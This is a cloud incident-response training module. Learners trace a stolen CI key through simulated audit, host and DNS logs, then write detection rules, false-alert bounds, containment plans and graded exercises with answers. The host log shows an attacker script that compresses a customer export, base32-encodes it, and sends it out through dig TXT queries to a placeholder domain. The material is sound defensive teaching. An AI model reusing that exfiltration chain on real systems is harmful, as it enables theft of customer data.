## Rehearsal B: Full Solo Run on a New Attack Path

### Advance Organizer

**Goal.** You receive logs you have never seen, from an intrusion that is still active. Unaided and against a clock, you deliver:

1. A timeline with a root cause.
2. A detection rule that survives small attacker changes, with stated false-alert limits.
3. An ordered containment and eradication plan.

**When this applies.** Use this procedure when you have several log sources, no vendor playbook (a pre-written response script shipped with a security product), and an attacker who may still be acting.

**What you already know**

- **Rehearsal A, rule report (ch09.it03):** a detection rule is delivered with its false-alert bounds and a statement of what still evades it.
- **Rehearsal A, plan (ch09.it04):** containment and eradication are ordered by dependency, and each step is verifiable and, where possible, reversible.
- **DNS smuggling (ch03.it06):** data can leave inside the names a host asks the Domain Name System (DNS) to look up.
- **Late events (ch07.it04):** a record's event time can be much earlier than the time your pipeline receives it.

**Two new ideas**

- **Time-boxed prioritization:** before you start, give each question a fixed time limit, and order the questions by what could change an urgent action. When a limit expires, write down what you have, mark what is unknown, and move on.
- **Interim situation report:** a short, timestamped update issued *during* the incident. It separates what is confirmed, suspected, and unknown, names the decision needed, and says when the next update will come.

**Terms used below**

| Term | Plain meaning |
| --- | --- |
| CI runner / build host | A server that automatically builds and releases software |
| Automation key | A long-term access key used by a script, not a person |
| Serverless function | Code the cloud runs on demand, with no server you manage |
| Resolver block (sinkhole) | Telling your DNS resolver to refuse or fake answers for a domain |
| `/dev/shm` | A Linux folder held in memory, not on disk |

> [!question] Entry Prediction  
> An alert says host `build01` is sending thousands of strange DNS queries. You also know that an automation key was used from a new address, and that someone created a cloud function that runs every hour.
>
> A responder terminates `build01` immediately. Name two things that can still go wrong, and one thing the responder has just lost.

> [!check]- Answer & Why  
> **Still wrong:** the key still works, so the attacker can act on other hosts. Temporary credentials already issued still work until they expire or are revoked. The hourly function runs in the cloud, not on `build01`.
>
> **Lost:** process memory, live connection state, and anything in `/dev/shm`.
>
> **Why:** the alert names where a *symptom* is visible. It does not name where the attacker's access lives. Killing the visible host first is often the wrong first move.

---

### Conceptual Why + Worked Example

#### A new path needs the same method, not the same answers

The tempting belief is that the next intrusion will look like the last one. Compare what a host-first habit expects with what this case contains.

| Host-first expectation | This case |
| --- | --- |
| A web server spawns a shell | A cloud management agent spawns the shell |
| The attacker connects to the host | No connection from the attacker to the host appears |
| Malware is a new file | Every program used is a normal system tool |
| Persistence is cron or an SSH key | Persistence is a cloud function on a schedule |
| Logs are complete when you look | Part of the DNS log arrives 21 minutes after you start |

What carries over is the method: **inventory, anchor, trace back, trace forward, report, contain, detect**.

#### The clock you set before reading anything

The DNS alert fired at 02:09 UTC and waited in a busy queue. You pick it up at **02:30**, which is T+0 (minute zero).

| Slot | Question | Output |
| --- | --- | --- |
| T+0 to 5 | What sources do I have, and can I trust their times? | Source inventory |
| T+5 to 12 | Is it active, and what does the attacker control? | Fast trace |
| T+12 to 15 | What must others know and decide? | Interim report 1 |
| T+15 to 25 | How do I stop it without destroying evidence? | Containment cutover |
| T+25 to 35 | What changed with new data? | Interim report 2, scope |
| T+35 to 60 | How do we catch the next variant? | Rule and eradication plan |

*Why this order:* the rule matters, but writing it at minute 5 changes nothing about what the attacker can do at minute 6.

#### Step 1: Inventory the sources (T+0 to 5)

| Source | What it shows | Data quality note |
| --- | --- | --- |
| Cloud audit log (management events) | API calls, key IDs, source addresses | Arrives minutes late; object reads are **not** enabled |
| Linux audit on `build01` | Process starts and arguments | Host clock is **90 s fast** (time-sync report) |
| Resolver query log | Names asked, by source IP | Records after 02:07 have not arrived |
| Flow and TLS metadata | Addresses, byte counts, SNI | Payloads are encrypted; built-in resolver traffic is not recorded |

The cloud records below are simplified to the fields that matter. IDs such as `AKIA-CI01` are shortened placeholders.

```text
c1 {"t":"01:52:10Z","event":"GetCallerIdentity","user":"ci-deploy","key":"AKIA-CI01","ip":"203.0.113.77"}
c2 {"t":"01:52:41Z","event":"ListUsers","key":"AKIA-CI01","ip":"203.0.113.77","error":"AccessDenied"}
   ... 11 more list calls until 01:53:30Z, several AccessDenied ...
c3 {"t":"01:55:02Z","event":"AssumeRole","key":"AKIA-CI01","role":"release-admin","session":"deploy","issuedKey":"ASIA-R1"}
c4 {"t":"01:57:20Z","event":"CreateFunction","key":"ASIA-R1","name":"log-rotate-helper","runsAs":"ops-admin"}
c5 {"t":"01:58:05Z","event":"PutRule","key":"ASIA-R1","name":"hourly-rotate","schedule":"rate(1 hour)"}
c6 {"t":"01:58:09Z","event":"PutTargets","key":"ASIA-R1","rule":"hourly-rotate","target":"log-rotate-helper"}
c7 {"t":"02:03:11Z","event":"SendCommand","key":"ASIA-R1","instance":"build01","commandId":"cmd-7f3a"}
```

`GetCallerIdentity` asks "who am I?". `AssumeRole` trades one identity for temporary credentials of a role. `SendCommand` tells the cloud's agent on a host to run a command.

Host record (date for all records: 2026-11-18):

```text
type=SYSCALL msg=audit(1794967483.114:88412): arch=c000003e syscall=59 success=yes ppid=812 pid=5120 auid=4294967295 uid=0 euid=0 comm="sh" exe="/usr/bin/dash"
type=EXECVE  msg=audit(1794967483.114:88412): argc=2 a0="sh" a1="/var/lib/cloud-agent/orchestration/cmd-7f3a/script.sh"
```

The shared serial `88412` joins the two lines into one event. Syscall 59 is `execve` on this processor type. The `auid` value 4294967295 means "no login user", which is normal for a service started at boot. The raw time is 02:04:43 on the host clock.

```text
cloud-agent (pid 812, root)
└─ sh .../cmd-7f3a/script.sh            (5120)  raw 02:04:43
   ├─ tar -czf /dev/shm/.c /srv/exports/customers.csv   raw 02:04:50
   ├─ base32 -w0 /dev/shm/.c   | fold -w60
   └─ dig TXT <60 chars>.000001.t.metrics-sync.example  raw 02:05:10
      dig TXT <60 chars>.000002.t.metrics-sync.example  ... repeated
```

Network records:

```text
d1 event=02:03:40Z arrived=02:05:02Z src=10.0.4.15 TXT <60 chars>.000001.t.metrics-sync.example
   ... about 1,000 unique names through 02:07:00Z ...
f1 02:00:05Z 10.0.4.15 -> 192.0.2.20:443 SNI=objects.cloud.example up=2.1 GB down=4 MB
f2 01:40:02Z 10.0.4.15 -> 192.0.2.9:443  SNI=agent.cloud.example   long-lived
```

> [!note] More logs are not automatically more signal  
> Flow `f1` is a huge upload during the attack window, and it is a distraction. The baseline shows the same job, destination, and similar size on 30 of the previous 30 nights. Without a baseline, adding this source would have sent you the wrong way. Without a common schema (actor, action, target, time), you could not join the sources at all.

#### Step 2: Anchor, trace, and correct the clock (T+5 to 12)

The **anchor** is the first DNS query. Trace backward to the cause, then forward to impact.

*Why correct time first:* on raw times, the first `dig` runs at 02:05:10, after the query it sent (02:03:40). An effect cannot come before its cause. Subtracting 90 s restores the order.

| Corrected UTC | Event | Link to previous step | Grade |
| --- | --- | --- | --- |
| 01:52:10 | `AKIA-CI01` used from an address never seen for it (c1) | Start | Use confirmed; leak inferred |
| 01:52:41–01:53:30 | Burst of list calls with denials (c2) | Same key: strong | Confirmed |
| 01:55:02 | Assumes `release-admin`, gets `ASIA-R1` (c3) | Same key: strong | Confirmed |
| 01:57:20–01:58:09 | Creates function and hourly schedule (c4–c6) | Issued key: strong | Confirmed; code behavior unknown |
| 02:03:11 | Sends `cmd-7f3a` to `build01` (c7) | Issued key: strong | Confirmed |
| 02:03:13 | Root script starts | Command ID in path: strong | Confirmed |
| 02:03:20 | Customer export compressed into memory | Child of script: strong | Confirmed |
| 02:03:40 onward | Encoded names sent by DNS | `dig` argument equals query name: strong | Confirmed |

**Competing hypothesis:** "The pipeline moved to a new runner." **Disconfirming query:** is there a change record or a scheduled pipeline run at 01:52? Here there is neither. The denied list calls and the new function also do not match the pipeline's past behavior.

```mermaid
flowchart TD
    K["Long-term key AKIA-CI01"] -->|"same key ID"| S["Role session ASIA-R1"]
    S -->|"issued key ID"| F["Function plus hourly schedule, runs as ops-admin"]
    S -->|"issued key ID"| C["Remote command cmd-7f3a"]
    C -->|"command ID in path"| P["Root script on build01"]
    P -->|"argument matches query name"| D["DNS to metrics-sync.example"]
    P -.->|"possible, not observed"| I["build01 instance role credentials"]
```

#### Step 3: Interim report 1 (T+12)

```text
SITREP 1 | 02:42Z | Severity: high, incident declared | Lead: on-call responder
CONFIRMED  ci-deploy key used from a new address; it assumed release-admin;
           that session created an hourly function and ran a root script on build01.
           At least ~1,000 encoded DNS queries carried data from a customer export.
SUSPECTED  The key leaked. build01's own cloud credentials may be exposed.
UNKNOWN    How the key leaked. Whether objects were read (not logged).
           DNS after 02:07 (not yet arrived). What the function does.
URGENT     Schedule is expected to fire about 02:58. [Inference from creation time]
DECIDE     By 02:45: approve pausing releases so the key and sessions can be cut.
NEXT       02:57Z
```

*Why send it now:* the release team owns a cost you are about to create. A decision maker cannot approve what exists only in your head.

#### Step 4: Contain (T+15 to 25)

**Why not kill the host?** Termination erases memory and `/dev/shm`, and leaves the key, session, and function untouched. Capture first. If the script is still running, **suspend** it, which freezes it and keeps its memory.

```mermaid
flowchart LR
    E["Capture and hash evidence"] --> H["Isolate build01 and revoke its role sessions"]
    subgraph CUT["One cutover window"]
        K["Deactivate key"] --> R["Revoke role sessions"] --> X["Disable schedule"]
        N["Block domain at resolver"]
        H
    end
```

| # | Action (precondition) | Verify | Rollback |
| --- | --- | --- | --- |
| 1 | Capture memory, connections, `/dev/shm/.c`, disk snapshot, function code (collection path works) | Hashes recorded | Not needed |
| 2 | Deactivate `AKIA-CI01`; do not delete (release team told) | New calls with it are refused | Reactivate |
| 3 | Revoke `release-admin` and `ops-admin` sessions issued before now (step 2 done) | `ASIA-R1` calls are denied | Remove the deny |
| 4 | Disable the schedule, keep the function (step 3 done) | State is disabled; no 02:58 run | Re-enable |
| 5 | Block `metrics-sync.example` at the resolver | Queries get the blocked answer | Remove block |
| 6 | Isolate `build01`, revoke its instance role sessions (step 1 done) | No new flows | Restore firewall rules |

**Why the order matters** (ch08.it04): revoking sessions before cutting the key lets the attacker simply assume the role again. Disabling the schedule while `ASIA-R1` still works lets them re-enable it. Cloud permission changes can take a short while to apply, so verify each one.

> [!warning] Isolation may not stop DNS  
> Some cloud firewalls do not filter traffic to the provider's built-in resolver (AWS security groups are an example). A host can look isolated while DNS smuggling continues, which is why step 5 is separate. A firewall change may also leave existing connections open, so check flow records.

#### Step 5: Absorb late data (T+25 to 35)

At 02:51 the delayed DNS batch arrives. It covers 02:07:00 to 02:19:40 and holds about 3,800 more names.

Each name carries a 60-character base32 label. Base32 stores 5 bits per character, so one label holds $60 \times 5 / 8 = 37.5$ bytes.

$$
4{,}800 \times 37.5 = 180{,}000 \text{ bytes} \approx 180 \text{ KB of compressed data}
$$

```text
SITREP 2 | 02:57Z
CHANGED    DNS total is ~4,800 names, ~180 KB compressed (was ~37 KB). Last query 02:19:40.
DONE       Key off, sessions revoked, schedule disabled, domain blocked, build01 isolated.
OPEN       Compare 180 KB with the compressed export; search all writes by both key IDs.
NEXT       03:30Z
```

**Root cause statement:** a long-lived `ci-deploy` key, usable from any network, could assume a role able to place code in two places (a function with a stronger role, and commands on hosts). How the key left your control is **unknown** and needs repository and pipeline-log searches. "Leaked key" describes initial access; the excessive, long-lived permission is the underlying weakness.

**Blast radius:** the key, `release-admin`, the `ops-admin` capability granted to the function, `build01` as root, its role credentials, and the customer export. Object reads remain a stated gap.

#### Step 6: Write the rule (T+35 to 55)

First, see why the obvious rule is weak.

| What you could match | Attacker's cost to change | Use it for |
| --- | --- | --- |
| Hash of `dig` or `tar` | None needed: same as on healthy hosts | Nothing |
| `203.0.113.77` | Minutes | Searching past logs |
| `metrics-sync.example` | Low: register another | Temporary block and search |
| New network for a key, then the ability to run code | High: must change how they operate | Durable detection |

**Required-step analysis:** a stolen key is often used from somewhere its owner does not use it, and the attacker must then gain the ability to run or persist something.

```yaml
rule: new_network_key_places_code
version: 1
requires: [eventTime, eventName, key, issuedKey, sourceIP]   # missing field -> dead-letter queue
entity: original long-term key        # follow issuedKey links, including role chaining
baseline: source networks seen per long-term key, previous 30 days
sequence:                             # ordered by event time, not arrival time
  - any call by the key from a network first seen for it
  - by that key or any session descended from it:
      [CreateFunction, UpdateFunctionCode, PutTargets, SendCommand, RunInstances]
window: 24h
exclude: approved (key, network) pairs, each with an expiry date
alert_key: [key, network, first_step_date]     # replays do not duplicate alerts
```

**Pipeline:** the stream is checked against the schema, each session is mapped back to its original key (keyed state that expires after 24 h), and the sequence is evaluated. A heartbeat alerts if the audit source goes silent.

**Replay tests:** the attack fires at c4. A normal pipeline deploying from its known network stays silent. An approved runner move stays silent.

| Evasion mutation | Result |
| --- | --- |
| Different attacker address or session name | Still caught |
| Uses the key directly, or chains more roles | Still caught |
| Waits more than 24 h after first use | **Missed** |
| Operates from the compromised runner itself | **Missed** |
| Uses a code-running call not in the list | **Missed** |

**False-alert bound.** The unit of analysis is one key on one day. Suppose shadow mode (running the rule without paging anyone) covers 40 keys for 30 days, 1,200 key-days, with zero false alerts. By the rule of three:

$$
\text{false positive rate} \le \frac{3}{1200} = 0.25\% \quad\Rightarrow\quad 0.0025 \times 40 = 0.1 \text{ false alerts per day}
$$

This is roughly a 95% upper bound, and it assumes independent, representative key-days, which repeated use of the same keys only approximates.

**Base rate check.** Assume 1 key-day in 10,000 is truly compromised and recall is 0.9. At the worst-case rate above:

$$
\text{precision} = \frac{0.9 \times 0.0001}{0.9 \times 0.0001 + 0.0025 \times 0.9999} \approx 3.5\%
$$

The true precision may be higher, but this test cannot show it. Report "at most about 0.1 false alerts per day", which your data supports, and do not promise high precision.

#### Step 7: Eradicate and recover (T+55 to 60)

1. Search every write by `AKIA-CI01` and `ASIA-R1` to complete the foothold inventory.
2. After copies are preserved, delete the function, schedule, and old key.
3. Replace the static key with short-lived role credentials, and narrow who may send commands or attach roles to functions.
4. Rebuild `build01` from a known-good image and rotate every secret it could read.

**Recovery exit criteria:** inventory complete, rotations done, and an agreed quiet period (for example, 7 days) with no use of old credentials or the blocked domain. Keep re-entry monitoring running afterwards, and hold a blameless review.

---

### Faded Example

Your chain rule would not catch DNS smuggling that starts some other way. Complete a second rule.

**Given:** the entity is (source host, parent domain). A 10-minute **sliding** window counts unique full names. A 30-day backtest contains 3,000,000 entity-windows.

| Threshold (unique names) | False alerts in 30 days |
| --- | --- |
| 100 | 90 |
| 500 | 6 |

Your team can absorb 2 alerts per day from this rule.

> [!question] Faded Step 1: Choose the operating point  
> For each threshold, compute the false positive rate and false alerts per day. Which do you choose? Does it still catch this attack, which sent about 300 names per minute?

> [!check]- Answer & Why
>
> - **100:** $90 / 3{,}000{,}000 = 0.003\%$, and $90/30 = 3$ per day. This exceeds capacity.
> - **500:** $6 / 3{,}000{,}000 = 0.0002\%$, and $6/30 = 0.2$ per day.
>
> Choose 500. The attack reaches about 3,000 names in 10 minutes and crosses 500 after about 100 seconds.
>
> **Why:** the choice needs both sides, the alert load *and* the attack replay. A quiet rule that misses the attack is useless.

> [!question] Faded Step 2: State the residual evasion  
> An attacker sends 499 names in every 10-minute period, 37.5 bytes each. How much can leave per day? Propose one addition.

> [!check]- Answer & Why  
> $499 \times 37.5 \approx 18.7$ KB per period. There are 144 periods per day, so about **2.7 MB per day** per host and parent domain stays below the rule. That is far more than the 180 KB stolen here.
>
> **Addition:** a second tier over 24 hours, for example 2,000 unique names. This limits an unnoticed attacker to about $1{,}999 \times 37.5 \approx 75$ KB per day. Backtest it separately, because its false alerts are different. Spreading data over many domains or hosts still evades, so write that down.
>
> **Why sliding, not tumbling:** with fixed back-to-back periods, 499 names just before a boundary and 499 just after would pass as two quiet periods.

> [!question] Faded Step 3: Handle the late batch  
> The pipeline's watermark allows 5 minutes of lateness. What happens to the batch that arrived at 02:51, and what must your design do? What if the 02:03–02:07 records had been late too?

> [!check]- Answer & Why  
> The records are 32 to 44 minutes late, so they miss the live windows and go to the **late-event path**. That path must re-evaluate the affected event-time windows and *update* the existing alert using a stable alert key, not raise duplicates or silently drop the records.
>
> If all records had been late, the live rule would have been silent. You need a **silent-source heartbeat** to report the collector problem and the late path to raise the alert afterwards.
>
> **Why:** "no alert" and "no data" must look different to the responder.

---

### Boundary Conditions & Failure Modes

| Condition | What breaks | What to do |
| --- | --- | --- |
| `issuedKey` is missing or renamed | The identity chain splits | Monitor field completeness; downgrade time-only links to weak |
| Host logs stop or were tampered with | Silence looks like inactivity | State the gap; use cloud and network sources |
| Script sends DNS itself, without `dig` | Argument-to-name link disappears | Use process-to-connection events; grade the link lower |
| Host uses encrypted DNS to an outside resolver | Your resolver sees no names | Fall back to flow, SNI, and destination rarity; restrict outside resolvers |
| Attacker's network enters the baseline | The next use looks familiar | Keep alerted values out of the baseline until cleared |
| One key serves many pipelines | Deactivation has a large business cost | Estimate impact, get a decision, issue replacements in the same cutover |
| Attacker is quiet and scope is unclear | Acting early may miss a foothold | Weigh watching against acting; record it in the decision log |
| A time limit expires without an answer | You may force a conclusion | Write "unknown", name the query that would settle it, and move on |

---

### Exit Check (Unassisted Problem & Transfer)

Set a 30-minute timer. Write your work before opening either answer.

> [!question] Exit 1: Unassisted run  
> At **14:20** you pick up an alert, "new systemd timer on db02", a production database server. Date: 2026-12-03. The host clock is **45 s slow**. Cloud times are accurate. DNS records from 13:55 onward will not arrive until 14:34.
>
> 
>
```text
c1 13:31:00Z AssumeRole key=AKIA-REPORT ip=198.51.100.200 role=data-reader issuedKey=ASIA-7
   (30-day baseline for AKIA-REPORT: only 192.0.2.44)
c2 13:32:40Z AssumeRole key=ASIA-7 role=db-maint issuedKey=ASIA-8
c3 13:36:12Z CreateAccessKey key=ASIA-8 user=svc-legacy newKey=AKIA-NEW
c4 13:40:05Z SendCommand key=ASIA-8 instance=db02 commandId=cmd-91c

h1 raw 13:39:22 sh .../cmd-91c/script.sh   parent=cloud-agent uid=0
h2 raw 13:39:30 write /etc/systemd/system/sys-health.{service,timer}
                and /usr/local/bin/sys-health   by child of h1
h3 raw 13:44:15 python3 /usr/local/bin/sys-health   parent=systemd (PID 1)
                connects to the internal resolver, port 53

d  13:45:01Z to 13:54:59Z: 30 unique A queries, <50 chars>.q.telemetry-cache.example
   (in two groups of 15, five minutes apart)
f  14:00:00Z db02 -> 192.0.2.61:443 SNI=updates.os.example up=12 KB down=310 MB
```
>
> Deliver: (a) corrected timeline with link strength, (b) interim report, (c) whether the two rules above fire, plus one improvement, (d) ordered containment.

> [!check]- Answer & Why  
> **(a) Timeline** (add 45 s to host times)
>
| UTC | Event | Link |
| --- | --- | --- |
| 13:31:00 | Report key used from a new network, gets `ASIA-7` | Start |
| 13:32:40 | Role chaining to `db-maint`, gets `ASIA-8` | Issued key: strong |
| 13:36:12 | New long-term key for `svc-legacy` | Issued key: strong |
| 13:40:05 | Command sent to `db02` | Issued key: strong |
| 13:40:07 | Root script runs | Command ID: strong |
| 13:40:15 | Timer and program written | Child of script: strong |
| 13:45:00 | Program runs under PID 1 | Path written by script: strong |
| 13:45:01 | Encoded DNS queries | Process connects to resolver at that time: moderate |
>
> Without correction, the script appears to run before the command was sent. Ancestry alone also fails: the timer's program descends from systemd, so the file path is what links it. The 310 MB flow is a download with tiny upload, so nothing ties it to exfiltration.
>
> **(b) Report:** *Confirmed:* stolen-key pattern, new long-term key, persistence on `db02`, at least 30 encoded queries (50 characters give 31.25 bytes, so about 0.9 KB). *Inferred:* if the timer kept running, about 105 queries through 14:15. *Unknown:* use of `AKIA-NEW`, data read, what else the root script did, how the key leaked. *Decide:* whether to disturb the database. *Next update:* a stated time soon after 14:34.
>
> **(c) Rules:** the 10-minute DNS tier stays silent (30 is far below 500). The 24-hour tier would need about 11 hours at this pace. The chain rule fires at c4 by following both role hops. **Improvement:** add credential creation (`CreateAccessKey`) to the second step, so it fires at 13:36:12. The invariant is gaining the ability to act later, not only running code.
>
> **(d) Containment**
>
> 1. Capture `db02` memory and connections, snapshot the disk, copy and hash the timer files.
> 2. Deactivate `AKIA-REPORT` **and** `AKIA-NEW`.
> 3. Revoke `data-reader` and `db-maint` sessions by issue time.
> 4. Block the domain at the resolver.
> 5. Stop and disable the timer. Revoke the sessions of `db02`'s instance role.
> 6. Verify each step, then search all activity by every key ID.
>
> **Why not isolate the database at once:** blocking the domain and stopping the timer closes the observed channel while the service stays up. This is a judgment with real risk, because a root script may have left other footholds. Log the decision, watch `db02` closely, plan a failover and rebuild, and isolate at once if new attacker activity appears.

> [!question] Exit 2: Transfer to a path with no host and no DNS  
> A key is used from a new network and assumes a role. That session copies the orders database disk into a snapshot (15:04), then grants an **outside cloud account** access to the snapshot (15:11). There are no unusual host, DNS, or flow records.
>
> Which of your rules fire? What do you change, what do you contain first, and what can you claim about data leaving?

> [!check]- Answer & Why  
> **Rules:** the DNS rules cannot fire. The chain rule as written is silent, because neither call is in its list.
>
> **Change:** broaden the second step to "gains durable or outside access": runs code, creates a credential, **or grants an external account access to data**. Replay and backtest the new version, because backup tools may legitimately share snapshots.
>
> **Contain:** in one cutover, remove the outside account's access, deactivate the key, and revoke the role's sessions. Removing the share is fast and reversible.
>
> **Claim:** the data was *available* to the outside account from 15:11 until removal. Whether it was copied is unknown from these records. Check what your provider records about shared snapshots, and treat the data as exposed for notification decisions until evidence says otherwise.
>
> **Why:** the data can move inside the provider's systems without crossing your network. No amount of extra flow logging would reveal it. The control-plane log does.

---

### Retention Anchors

**Decision triggers**

| When you see... | Do this |
| --- | --- |
| An alert on one host | Ask where the attacker's *access* lives before touching the host |
| An effect timed before its cause | Check clock offsets before doubting the chain |
| A temporary key | Find who issued it, back to the long-term source |
| A scheduled persistence item | Treat its next run as your deadline |
| A count taken while records are still arriving | Report it as "at least" |
| A time limit expiring | Write the unknown down and move on |

**Invariants**

- The path changes; the method holds: inventory, anchor, trace back, trace forward, report, contain, detect.
- Preserve evidence, cut the credential source, revoke what it issued, then remove persistence.
- Every rule ships with a false-alert bound and a list of what it misses.
- "Confirmed", "inferred", and "unknown" stay separate in every report.

**Error traps**

- Expecting the last intrusion's entry point and persistence.
- Treating a blocked IP or file hash as lasting detection.
- Adding log volume without baselines, schema, or a question it answers.
- Killing the host first.
- Assuming that firewall isolation also stops DNS.
